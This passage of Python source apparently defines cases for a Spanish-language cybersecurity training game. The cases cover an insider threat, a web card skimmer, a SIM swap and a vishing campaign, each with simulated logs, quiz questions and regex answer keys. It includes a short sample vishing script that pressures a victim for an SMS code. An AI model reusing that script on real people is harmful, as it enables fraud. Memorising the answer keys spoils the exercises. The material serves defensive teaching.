       Q("¿Qué control cierra estos canales?", [r"usb|dispositivo|dlp|bloque"], "bloquear USB", ["Impide conectar almacenamiento externo.", "bloquear USB / control de dispositivos"])],
      ["usb_eventos.log"], defense="Bloqueo de dispositivos USB, filtrado de nubes personales y DLP en el equipo.", alias=T),
    _case(114, "Topo 4 · Correlación y debido proceso", 1700, "Alto", [
        "Una sola fuente puede engañar; el valor está en correlacionar badge, VPN y equipo. Aquí el mismo usuario aparece en dos lugares a la vez.",
        "En un caso interno hay personas reales: se escala a RR. HH. y Legal, con evidencia íntegra y sin acusaciones precipitadas."],
      [_cc("Lee la correlación de eventos.", "correlacion.txt", origen="Es el resultado de correlacionar eventos de varias fuentes (SIEM) durante la investigación del analista."),
       _rv(Q("¿Qué sugiere que la cuenta esté en la oficina y conectada desde fuera a la vez?", [r"compart|complice|dos personas|credencial|robad"], "credenciales compartidas o un cómplice", ["Dos personas usando la misma cuenta.", "credenciales compartidas o un cómplice externo"]), "Posible cómplice", "VPN externa 203.0.113.140 mientras mrios está en la oficina"),
       Q("¿A quién se escala primero un caso interno?", [r"rrhh|recursos humanos|legal|juridic"], "RR. HH. y Legal", ["No a un foro público.", "a RR. HH. y Legal"]),
       _rv(Q("¿Qué principio protege al sospechoso? (una idea)", [r"inocencia|debido proceso|privacidad|proporcional"], "presunción de inocencia", ["Nadie es culpable sin pruebas.", "presunción de inocencia y debido proceso"]), "Resultado", "Caso interno escalado a RR. HH. y Legal con evidencia íntegra")],
      ["correlacion.txt"], defense="Evidencia íntegra, correlación de fuentes y proceso formal: la investigación interna debe ser proporcional y respetuosa.", alias=T),
    # ── ARANEA · skimmer web ──
    _case(115, "Aranea 1 · Un script de más", 1100, "Medio", [
        "ARANEA roba tarjetas inyectando un script en el pago de tiendas online (skimming web). Todo está en el HTML que carga el navegador.",
        "Cualquier script que no pertenezca a la tienda en la página de pago es una alerta."],
      [_cc("Lee el HTML de la página de pago.", "checkout.html", origen="Saldría de ver el código fuente de la página (Ctrl+U) o de inspeccionar la red con DevTools durante una compra real."),
       _gp("Filtra todas las líneas con scripts.", "script", "checkout.html"),
       _rv(Q("¿De qué dominio ajeno se carga un script? (dominio)", [r"cdn-estadisticas"], "cdn-estadisticas.example", ["No es de la tienda.", "cdn-estadisticas.example"]), "Script inyectado", "https://cdn-estadisticas.example/tag.js en la página de pago"),
       Q("¿Qué política restringe de dónde se pueden cargar scripts? (siglas)", [r"csp|content.?security"], "CSP", ["Content Security Policy.", "CSP"]),
       Q("¿Qué atributo verifica la integridad de un script externo? (siglas)", [r"sri|integrity|integridad"], "SRI", ["Subresource Integrity.", "SRI (integrity)"])],
      ["checkout.html"], defense="CSP estricta, SRI en scripts externos, inventario de scripts de terceros y monitoreo del checkout.", alias=A),
    _case(116, "Aranea 2 · Lo que roba el skimmer", 1300, "Alto", [
        "El código del skimmer, ya desofuscado en laboratorio, muestra qué roba y adónde lo envía.",
        "Recoger los datos del formulario en el momento del envío es la técnica clásica del skimming (también llamado Magecart)."],
      [_cc("Lee el código del skimmer desofuscado.", "skimmer_deobf.js", origen="Saldría de desofuscar JavaScript malicioso capturado en el navegador (de4js o revisión manual) durante la respuesta a un incidente de skimming."),
       _gi("Busca la línea que envía los datos (sendBeacon).", "beacon", "skimmer_deobf.js"),
       _rv(Q("¿A qué dominio envía los datos robados?", [r"pagos-seguros-cdn"], "pagos-seguros-cdn.example", ["Está en la URL de sendBeacon.", "pagos-seguros-cdn.example"]), "Servidor de robo", "pagos-seguros-cdn.example/collect"),
       Q("¿Qué datos roba? (una idea)", [r"tarjeta|cvv|card|pago"], "número de tarjeta y CVV", ["Los campos del formulario.", "número de tarjeta, CVV y nombre"]),
       Q("¿Cómo se llama este tipo de ataque? (una palabra)", [r"magecart|skimm"], "skimming", ["Como un lector falso en un cajero.", "skimming (Magecart)"])],
      ["skimmer_deobf.js"], defense="Bloquea los dominios de exfiltración, cambia los secretos del sitio y avisa a tu procesador de pagos.", alias=A),
    _case(117, "Aranea 3 · La puerta de entrada", 1500, "Alto", [
        "Para inyectar el script, ARANEA tuvo que entrar en la tienda. Casi siempre por un componente desactualizado.",
        "Los logs de acceso del sitio muestran qué ruta explotó y desde qué IP."],
      [_cn("Cuenta cuántas peticiones tocaron el plugin viejo-slider.", "viejo-slider", "acceso_admin.log"),
       _ucnt("Agrupa esas peticiones por IP (la IP está en la 1ª columna).", "viejo-slider", 1, "acceso_admin.log"),
       _rv(Q("¿Qué componente desactualizado fue la puerta de entrada? (nombre)", [r"viejo.?slider|slider|plugin"], "viejo-slider", ["Está en la URL.", "el plugin viejo-slider"]), "Puerta de entrada", "plugin desactualizado «viejo-slider»"),
       _rv(Q("¿Qué IP lo explotó?", [r"203\.0\.113\.140"], "203.0.113.140", ["La que aparece en el conteo.", "203.0.113.140"]), "IP de acceso", "203.0.113.140 · la misma que usó la cuenta «mrios» (caso TOPO)"),
       Q("¿Qué práctica habría evitado la entrada? (una idea)", [r"actualiz|parche|patch|mantener"], "actualizar", ["Mantener todo al día.", "mantener los plugins actualizados"])],
      ["acceso_admin.log"], defense="Parches al día, inventario de plugins, WAF y revisión de integridad de archivos.", alias=A),
    _case(118, "Aranea 4 · Desmontar la red", 2000, "Alto", [
        "Para cortar el robo hay que quitar el script, rotar secretos, dar de baja los dominios y avisar a los afectados.",
        "Los dominios maliciosos se reportan al registrador o al hosting. Los datos de tarjeta se rigen por PCI DSS."],
      [_cc("Lee el plan de desmontaje.", "takedown.txt", origen="Es el plan de desmontaje (takedown) que redacta el propio equipo legal/de seguridad antes de pedir el retiro de un sitio fraudulento."),
       _cn("Cuenta cuántas acciones del sitio siguen pendientes ([falta]).", "[falta]", "takedown.txt"),
       Q("¿A quién reportas un dominio malicioso para que lo den de baja?", [r"registrador|hosting|proveedor|abuse|registro"], "al registrador o al hosting", ["Aparece junto a cada dominio.", "al registrador o al proveedor de hosting"]),
       Q("¿Qué estándar protege los datos de tarjeta? (siglas)", [r"pci"], "PCI DSS", ["Última línea del archivo.", "PCI DSS"]),
       _rv(Q("¿Qué haces con los clientes afectados?", [r"notific|avis|inform"], "notificarles", ["Tienen derecho a saberlo.", "notificarles el incidente"]), "Resultado", "ARANEA desmontada: dominios reportados, secretos rotados y clientes notificados")],
      ["takedown.txt"], defense="Plan de respuesta documentado, rotación de credenciales y notificación a clientes y autoridades.", alias=A),
]

def _files3():
    f = {}
    f["sim_swap.log"] = "\n".join([
        "09:02 llamada-entrante linea-5551234 desde-VoIP-198.51.100.23 asesor-lucia", "09:05 verificacion-identidad linea-5551234 datos-publicos-aceptados",
        "09:07 cambio-SIM linea-5551234 nueva-SIM-8899 solicitada-por-telefono", "09:08 SIM-anterior-desactivada linea-5551234",
        "09:10 SMS-codigo linea-5551234 banco-demo OTP-recibido-en-SIM-8899", "09:12 SMS-codigo linea-5551234 correo-demo OTP-recibido-en-SIM-8899",
        "09:30 llamada-entrante linea-5559876 desde-VoIP-198.51.100.23 asesor-lucia", "09:34 cambio-SIM linea-5559876 nueva-SIM-8900 solicitada-por-telefono"]) + "\n"
    f["guion_vishing.txt"] = "\n".join([
        "[SIRENA] Buenos días, le llamo del departamento de seguridad de su banco.", "[SIRENA] Detectamos un cargo sospechoso. Necesito verificar su identidad AHORA.",
        "[SIRENA] No cuelgue, si lo hace se bloqueará su cuenta por seguridad.", "[SIRENA] Dígame el código que le acaba de llegar por mensaje para cancelar el cargo.",
        "[VICTIMA] ¿Seguro que es necesario?", "[SIRENA] Es urgente. Su dinero está en riesgo, no hable con nadie más."]) + "\n"
    f["llamadas_vishing.txt"] = "\n".join(
        [f"{h} VoIP-198.51.100.23 -> victima-{n} duracion={d}s" for h, n, d in (("10:01", "A", 240), ("10:20", "B", 310), ("10:41", "C", 95), ("11:05", "D", 280), ("11:30", "E", 360))]) + "\n"
    rows = ["hash,desde,hacia,monto"]
    for i, (a, b, m) in enumerate((("victimaA", "mula-01", 900), ("victimaB", "mula-01", 1200), ("victimaC", "mula-02", 700), ("victimaD", "mula-01", 1500), ("victimaE", "mula-03", 800), ("mula-01", "sirena-W5", 3200), ("mula-02", "sirena-W5", 650), ("mula-03", "sirena-W5", 750))):
        rows.append(f"p{i},{a},{b},{m}")
    f["pagos_mulas.csv"] = "\n".join(rows) + "\n"
    f["plan_cierre.txt"] = "\n".join([
        "ACCIONES CONTRA SIRENA", "[falta] Reportar la numeración VoIP al operador y a la autoridad", "[falta] Congelar las cuentas mula (banco)", "[falta] Avisar a las víctimas",
        "[hecho] Preservar registros de llamadas", "Recomendación a usuarios: usar app autenticadora o llave de seguridad, no SMS", "Recomendación a operadoras: verificación fuerte antes de cambiar SIM"]) + "\n"
    return f

_vm.FILE_CONTENT.update(_files3())

S = "SIRENA"
CASES += [
    _case(119, "Sirena 1 · El cambio de SIM", 1200, "Medio", [
        "En un SIM swap, el criminal convence a la operadora de pasar tu número a una SIM suya; así recibe tus códigos SMS.",
        "El registro de la operadora muestra el orden exacto: llamada, verificación débil, cambio de SIM y códigos recibidos."],
      [_cc("Lee el registro de la operadora.", "sim_swap.log", origen="Es el registro que conserva la operadora telefónica de un cambio de SIM, revisado durante la investigación del fraude."),
       _gp("Filtra los cambios de SIM.", "cambio-SIM", "sim_swap.log"),
       _cn("Cuenta cuántas líneas sufrieron cambio de SIM.", "cambio-SIM", "sim_swap.log"),
       _rv(Q("¿Desde qué IP VoIP se hicieron las llamadas?", [r"198\.51\.100\.23"], "198.51.100.23", ["Está en las llamadas entrantes.", "198.51.100.23"]), "Origen de llamadas", "VoIP 198.51.100.23 · la misma IP que ESPECTRO"),
       Q("¿Qué falló en la operadora? (una idea)", [r"verific|identidad|debil|datos publicos"], "verificación débil", ["Aceptó datos públicos.", "verificación de identidad débil"])],
      ["sim_swap.log"], defense="Operadoras: verificación fuerte y espera antes del cambio de SIM. Usuarios: PIN en la línea y autenticador en vez de SMS.", alias=S),
    _case(120, "Sirena 2 · Ingeniería social por voz", 1300, "Medio", [
        "El vishing (phishing por voz) no hackea sistemas: manipula personas con urgencia, autoridad y miedo.",
        "Reconocer esas palancas es la mejor defensa; ningún banco pide tu código por teléfono."],
      [_cc("Lee el guion de la llamada.", "guion_vishing.txt", origen="Es el guion que redacta el propio equipo en un ejercicio autorizado de ingeniería social, o el que se reconstruye de una denuncia real de vishing."),
       _gi("Busca la palabra «urgente» (ignora mayúsculas).", "urgente", "guion_vishing.txt"),
       Q("¿Qué dato clave intenta que le digas? (una idea)", [r"codigo|código|otp"], "el código de verificación", ["Llega por mensaje.", "el código que llega por SMS"]),
       _rv(Q("¿Qué táctica psicológica domina el guion? (una idea)", [r"urgenc|miedo|presion|autoridad"], "urgencia y miedo", ["Todo es «ahora».", "urgencia, miedo y falsa autoridad"]), "Técnica", "vishing: urgencia + falsa autoridad"),
       Q("¿Debes dar un código por teléfono? (si/no)", [r"^no\b"], "no", ["Ningún banco lo pide.", "no, nunca"])],
      ["guion_vishing.txt"], defense="Cuelga y llama tú al número oficial. No compartas códigos; las prisas son la señal de alarma.", alias=S),
    _case(121, "Sirena 3 · Cuentas mula", 1500, "Alto", [
        "El dinero robado pasa por cuentas «mula» antes de llegar al criminal. Seguir los pagos descubre a quién se concentra.",
        "Contar destinos repetidos señala la mula principal."],
      [_cc("Lee los pagos de las víctimas.", "pagos_mulas.csv", origen="Saldría de los registros de un procesador de pagos o una app de transferencias, obtenidos por el equipo antifraude durante la investigación."),
       C("Cuenta cuántos pagos recibió cada destino (3ª columna, separador coma).", "awk", [r"(awk\s+-F,?\s*'\{print\s+\$3\}'\s+pagos_mulas\.csv|cut\s+-d,\s+-f3\s+pagos_mulas\.csv)\s*\|\s*sort\s*(-\w+\s*)?\|\s*uniq\s+-c"],
         "cut -d, -f3 pagos_mulas.csv | sort | uniq -c", None, ["cut -d, -f3 extrae la columna 3.", "Escribe: cut -d, -f3 pagos_mulas.csv | sort | uniq -c"]),
       _rv(Q("¿Qué mula recibe más pagos?", [r"mula.?01"], "mula-01", ["La que más aparece.", "mula-01"]), "Mula principal", "mula-01 (3 víctimas)"),
       _rv(Q("¿A qué wallet se concentra todo al final?", [r"sirena.?w5|w5"], "sirena-W5", ["Última parte del archivo.", "sirena-W5"]), "Wallet final", "sirena-W5"),
       Q("¿A quién pides congelar las cuentas mula?", [r"banco|autoridad|entidad"], "al banco", ["Al que tiene la cuenta.", "al banco, con denuncia"])],
      ["pagos_mulas.csv"], defense="Los bancos pueden congelar cuentas con una denuncia formal; actúa rápido para recuperar fondos.", alias=S),
    _case(122, "Sirena 4 · Cierre y protección", 1900, "Alto", [
        "Para cerrar el caso: reportar la numeración, congelar mulas, avisar a las víctimas y recomendar defensas.",
        "La mejor defensa del usuario es no depender del SMS: app autenticadora o llave de seguridad."],
      [_cc("Lee el plan de cierre.", "plan_cierre.txt", origen="Es el plan de cierre que redacta el propio equipo de respuesta a incidentes."),
       _cn("Cuenta las acciones pendientes ([falta]).", "[falta]", "plan_cierre.txt"),
       Q("¿Qué es mejor que el SMS para el segundo factor?", [r"autentic|app|llave|fido|token"], "app autenticadora o llave", ["Última recomendación a usuarios.", "app autenticadora o llave de seguridad"]),
       Q("¿Qué línea protege contra el SIM swap en tu operadora? (una idea)", [r"pin|contrasena|contraseña|bloqueo"], "PIN de la línea", ["Una clave extra.", "un PIN o bloqueo de cambio de SIM"]),
       _rv(Q("¿Qué haces con la evidencia de llamadas?", [r"preserv|guard|entreg|autoridad"], "preservarla y entregarla", ["Cadena de custodia.", "preservarla y entregarla a la autoridad"]), "Resultado", "SIRENA desarticulada · expediente a las autoridades")],
      ["plan_cierre.txt"], defense="Plan de respuesta, notificación a víctimas y 2FA sin SMS.", alias=S),
]
ADVERSARIES = [
    dict(alias=ALIAS, icon="🏴", crime="phishing, inyección SQL y extorsión", ids=[c["id"] for c in CASES if c["alias"] == ALIAS]),
    dict(alias=K, icon="🐙", crime="ransomware y doble extorsión", ids=[c["id"] for c in CASES if c["alias"] == K]),
    dict(alias=T, icon="🐀", crime="amenaza interna y fuga de datos", ids=[c["id"] for c in CASES if c["alias"] == T]),
    dict(alias=A, icon="🦂", crime="skimming web y robo de tarjetas", ids=[c["id"] for c in CASES if c["alias"] == A]),
    dict(alias=S, icon="🧜", crime="SIM swap y vishing (ingeniería social por voz)", ids=[c["id"] for c in CASES if c["alias"] == S]),
]
LEVELS.extend(CASES)
LEVEL_ICON.update({101: "📜", 102: "📧", 103: "🧬", 104: "📄", 105: "💰", 106: "🏴", 107: "🦠", 108: "🔬", 109: "📡", 110: "🔓",
                   111: "🌙", 112: "📥", 113: "💽", 114: "📑", 115: "🛒", 116: "💳", 117: "🚪", 118: "🧹", 119: "📱", 120: "☎️", 121: "🐴", 122: "🛡"})
BADGE_ICON.update({"kraken": "🐙", "topo": "🐀", "aranea": "🦂", "sirena": "🧜", "cazador_todos": "🏆"})
CASE_IDS = [c["id"] for c in CASES]
TOTAL_BOUNTY = sum(c["bounty"] for c in CASES)
